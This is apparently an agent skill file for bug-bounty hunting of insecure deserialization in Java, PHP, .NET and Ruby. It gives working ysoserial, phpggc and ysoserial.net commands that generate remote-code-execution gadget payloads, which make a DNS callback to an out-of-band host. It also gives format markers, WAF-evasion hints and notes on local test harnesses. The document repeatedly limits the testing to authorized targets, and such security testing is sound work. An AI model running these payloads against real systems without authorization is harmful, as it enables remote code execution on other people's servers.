---
name: deserialization-hunt
description: "Use when a request carries serialized Java, PHP, or .NET."
version: 1.1.0
author: Hermes Agent
license: MIT
platforms: [linux, macos, windows]
metadata:
  hermes:
    tags: [BugBounty, WebAPI, Deserialization, Java, PHP, DotNet]
    related_skills: [web-api-bounty-hunt, finding-validation-gate, evidence-hygiene]
---

# Deserialization hunt

Owns one class: user-controlled data that a server passes to a native
deserializer. The deliverable is a proven gadget execution or file read on an
authorized target, with an out-of-band callback as evidence, not a decoder
error.

## When to Use

- A cookie, parameter, hidden field, body, header, or session blob carries a
  serialized object.
- A response sets `application/x-java-serialized-object`, or a body contains
  `rO0AB`, `AC ED 00 05`, `O:`, `a:`, or `AAEAAAD`.
- A form posts `__VIEWSTATE`, or JSON carries `$type` or `__type`.
- A file upload is later touched through `phar://` or a session handler.
- Not for SQL injection, template injection, or plain JSON without type
  metadata; those have their own skills.

## Procedure

### 1. Identify the format

| Family | Marker | Where it hides |
|--------|--------|----------------|
| Java | hex `AC ED 00 05`, base64 `rO0AB` | cookies, `Content-Type: application/x-java-serialized-object`, RMI, JMX |
| PHP | `O:8:"Class":...`, `a:2:{...}`, `s:4:"..."` | cookies, hidden fields, session files, `phar://` metadata |
| .NET BinaryFormatter | base64 `AAEAAAD/////` (header `00 01 00 00 00 FF FF FF FF`) | ViewState, cookies, binary fields |
| .NET JSON | `$type` (Json.NET) or `__type` (JavaScriptSerializer) | JSON bodies |
| Python | `\x80\x04` pickle | cookies, ML endpoints, job queues |
| Ruby | `\x04\x08` Marshal | cookies, cache |

Decode one sample before touching it. Java and .NET binaries are not
hand-editable; generate a new object instead.

### 2. Prove control with a benign mutation

- Java: deserialize locally, change one field, reserialize. Never patch length
  bytes by hand.
- PHP: lengths are byte counts; regenerate the object, do not hand-edit
  multibyte strings.
- .NET: ViewState needs the right formatter and, if MAC is on, the machineKey;
  BinaryFormatter payloads are generated.
- Send the mutated value and compare the response or object state with the
  original. A different error, a changed field, or a changed redirect proves the
  data reaches the deserializer.

### 3. Fingerprint the stack

- Headers, error pages, static files, cookies, and JS bundles.
- Java: `commons-collections`, `spring`, `groovy`, `xstream`, `fastjson`,
  `jackson`, `snakeyaml`, `hessian`, `kryo`.
- PHP: Laravel, Symfony, WordPress, Magento, Drupal, Guzzle, Monolog, Yii.
- .NET: ViewState MAC, `machineKey`, Json.NET version, `TypeNameHandling`,
  target framework.
- Match a gadget to the exact version range. A chain that needs
  commons-collections 3.1 fails on 4.x.

### 4. Generate an out-of-band-only payload

Use a unique callback host per attempt. Never use `calc.exe`, `whoami`, or a
destructive command on a live target.

Java, tested on Temurin 21 with ysoserial-all 0.0.6:

```bash
FLAGS="--add-opens java.base/java.net=ALL-UNNAMED \
--add-opens java.base/java.util=ALL-UNNAMED \
--add-opens java.base/java.lang=ALL-UNNAMED \
--add-opens java.base/java.lang.reflect=ALL-UNNAMED \
--add-opens java.base/java.lang.invoke=ALL-UNNAMED"

java $FLAGS -jar ysoserial-all.jar URLDNS "http://<collab>/x" > urldns.bin
java $FLAGS -jar ysoserial-all.jar CommonsCollections6 \
  "cmd /c nslookup <collab>" > cc6.bin
```

`URLDNS` is the dependency-free detector: it triggers a DNS lookup on
deserialization. The generated files start `ac ed 00 05`. Without the
`--add-opens` flags, Java 17+ throws `InaccessibleObjectException` before
writing any bytes.

End-to-end check on this host: a local `ObjectInputStream` harness deserialized a
1304-byte CommonsCollections6 payload and executed
`cmd /c echo pwned2> marker2.txt`; the marker appeared after about one second.
Wait for the command; an immediate check can race it.

A ready harness is in `scripts/java-harness/`: `run.sh` compiles a minimal
`ObjectInputStream` consumer, generates `URLDNS` and `CommonsCollections6`,
feeds both, and checks the marker. Run it with
`YSOSERIAL_JAR=/path/to/ysoserial-all.jar bash run.sh` from git-bash, WSL, or
Linux with JDK 17+.

PHP, with phpggc (WSL or a lab container):

```bash
git clone https://github.com/ambionics/phpggc
./phpggc -l laravel
./phpggc Laravel/RCE9 system 'nslookup <collab>' -b
```

Use `--test-payload` against a local framework install before sending anything
to the target. `--fast-destruct` improves `__destruct` reliability.

.NET, with ysoserial.net:

```powershell
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter `
  -c "cmd /c nslookup <collab>" -o base64
ysoserial.exe -g TypeConfuseDelegate -f LosFormatter `
  -c "cmd /c nslookup <collab>" -o base64
```

Windows Defender can block the ysoserial.net zip: the file exists but reads fail
with "no read permission". Use a lab VM or a scoped exclusion; never disable
Defender globally.

The Java commands were executed on this host. The PHP and .NET commands come
from the tools' documentation and need a lab run before target use.

### 5. Deliver in the expected shape

- Cookie, hidden field, body, header, filename, session, or ViewState.
- Base64, URL-encode, gzip, or wrap in the app's envelope as required.
- Keep the original content type and parameter name.
- For PHP PHAR, upload a valid phar file, then trigger a file operation on a
  `phar://` path.

### 6. Confirm and stop

- OOB hit with the unique host and a timestamp.
- File read marker or command output only if the program allows it.
- Stop at the first proof. No lateral movement, no persistence, no data
  exfiltration beyond the marker.

## Language Notes

### Java

- `readObject` runs before application logic; impact can land even when the
  request returns an error.
- Gadget availability is classpath-dependent. `URLDNS` for detection, then a
  chain that matches the libraries you found.
- JNDI injection (`ldap://`, `rmi://`) is a separate path: any lookup sink can
  be enough; Log4Shell is one instance.
- Other formats: Jackson default typing, Fastjson autotype, XStream, SnakeYAML,
  Hessian, Kryo. Each has its own allowlist bypass history; fingerprint the
  version.

### PHP

- Magic methods: `__wakeup`, `__destruct`, `__toString`, `__call`, `__get`.
- `unserialize()` on user input is the sink. `allowed_classes => false` is the
  mitigation; check whether it is set.
- POP chains come from installed libraries. phpggc maps framework to chain.
- PHAR deserialization happens when a file operation touches `phar://`; the
  metadata is deserialized even without an explicit `unserialize()` call.
- PHP 8 changed some behaviors; test the target version.
- A ready harness is in `scripts/php-harness/`: pinned Monolog 3.1.0, phpggc
  `Monolog/RCE8`, and a `unserialize()` consumer. Tested with PHP 8.3.6: the
  chain returned `Monolog\Handler\GroupHandler`, ran `id`, and created the marker.
  Run it with `PHPGGC=/path/to/phpggc/phpggc bash run.sh`.

### .NET

- BinaryFormatter is disabled by default on .NET 5+; older Framework apps still
  use it.
- ViewState: `__VIEWSTATE` is base64; with MAC enabled you need the machineKey.
  `ObjectStateFormatter` and `LosFormatter` are the usual formatters.
- Json.NET `TypeNameHandling.All/Auto` plus `$type`; JavaScriptSerializer
  `__type`.
- ysoserial.net formatters: BinaryFormatter, LosFormatter,
  ObjectStateFormatter, SoapFormatter, NetDataContractSerializer, Json.NET.
- A callback harness is in `scripts/dotnet-harness/`: a `[OnDeserialized]` gadget
  that works under Mono 6.8 and .NET Framework 4.8. It is not a ysoserial.net
  chain; that tool's generators fail under Mono (tested), so real chains need a
  Windows VM or Windows CI runner.

### Ruby

- `Marshal.load` reaches attacker objects through two dispatch paths: **gated**
  (`marshal_load` needs `respond_to?` true) and **ungated** (`hash`, `eql?`,
  `<=>` fire directly). A method-erased proxy dies on the gated path and works
  as a Hash key on the ungated one. Which methods are entry points versus links
  is format-specific; `to_s` is a link, never an entry point.
- `Marshal.load` takes only `proc` and `freeze:`, not `permitted_classes:`. A
  proc allowlist runs after the hook fired, so it cannot veto; Psych's tag check
  before revival can. Read the order, not the intent.
- `YAML.unsafe_load` adds a soft gate: `init_with` is reached through an ordinary
  `respond_to?`, so `method_missing` intercepts it.
- CVE-2026-41316: ERB's `@_init` guard is bypassed by `def_module`, `def_method`
  and `def_class`, which evaluate template source. Any app with `erb` plus
  `activesupport` that calls `Marshal.load` on untrusted data is in scope. Fixed
  in erb 4.0.3.1, 4.0.4.1, 6.0.1.1, 6.0.4. Fingerprint the gem before planning
  the chain.
- Tables, the CVE scope and a hunt checklist: `references/ruby-marshal-gating.md`.

## Pitfalls

- A decode error is not a finding. Prove execution or file read.
- Java payloads are binary; hand-editing length bytes corrupts them.
- PHP string lengths are byte counts, not character counts.
- Gadget version mismatch is the top false negative. Fingerprint first.
- WAFs block `rO0AB` and `AC ED`; encode, compress, or split only if the app
  accepts it.
- Blind targets: DNS only, unique host, timestamp. Do not blind-fire RCE
  commands.
- Signed ViewState without a leaked machineKey is a dead end; do not brute-force
  it.
- Scope first. A deserialization probe is an RCE attempt; only run it on an
  authorized target.

## Evidence

Keep the raw request with the payload (redacted), the response, the decoded
bytes or base64, the OOB log with timestamp, the version evidence, and the
impact statement. Mark the chain as a claim until the program reproduces it.

## References

- [references/ruby-marshal-gating.md](references/ruby-marshal-gating.md) gated
  versus ungated dispatch, Psych soft gate, CVE-2026-41316 and Ruby checklist
- [references/format-and-tool-matrix.md](references/format-and-tool-matrix.md)
- [scripts/java-harness/](scripts/java-harness/) local consumer, runner, and README
- [scripts/php-harness/](scripts/php-harness/) Monolog gadget lab with phpggc
- [scripts/dotnet-harness/](scripts/dotnet-harness/) BinaryFormatter callback lab
- PortSwigger, Insecure deserialization
- OWASP Deserialization Cheat Sheet
- ysoserial, phpggc, ysoserial.net
